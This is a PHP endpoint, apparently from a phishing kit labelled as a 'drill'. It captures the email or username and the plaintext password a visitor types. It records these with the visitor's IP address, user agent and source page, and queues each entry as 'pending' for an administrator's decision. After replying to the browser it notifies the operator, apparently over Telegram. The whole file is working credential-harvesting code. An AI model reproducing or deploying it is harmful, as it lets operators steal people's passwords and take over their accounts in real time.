<?php
/**
 * Capture what the visitor typed. The administrator decides what happens next.
 */

require_once __DIR__ . '/_store.php';

$payload = drill_input();

$identifier = '';
foreach (array('email', 'identifier', 'username') as $field) {
    if (isset($payload[$field]) && $payload[$field] !== '') {
        $identifier = trim((string) $payload[$field]);
        break;
    }
}
$password = isset($payload['password']) ? (string) $payload['password'] : '';

if ($identifier === '') {
    drill_json(array('ok' => false, 'error' => 'missing_identifier'), 422);
}
if ($password === '') {
    drill_json(array('ok' => false, 'error' => 'missing_password'), 422);
}

$item = array(
    'id' => bin2hex(random_bytes(12)),
    'identifier' => $identifier,
    'password' => $password,
    'page' => isset($payload['page']) ? (string) $payload['page'] : '',
    'looks_like_email' => (bool) preg_match('/^[^@\s]+@[^@\s]+\.[^@\s]+$/', $identifier),
    'ip' => drill_client_ip(),
    'user_agent' => substr(isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '', 0, 200),
    'created_at' => gmdate('c'),
    'decision' => 'pending',
    'decided_at' => null,
);

drill_add($item);

// Answer first, notify afterwards: the participant must not wait for Telegram.
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');
echo json_encode(array('ok' => true, 'id' => $item['id'], 'status' => 'pending'));
if (function_exists('fastcgi_finish_request')) {
    fastcgi_finish_request();
} else {
    @flush();
}
ignore_user_abort(true);
drill_notify($item);
exit;
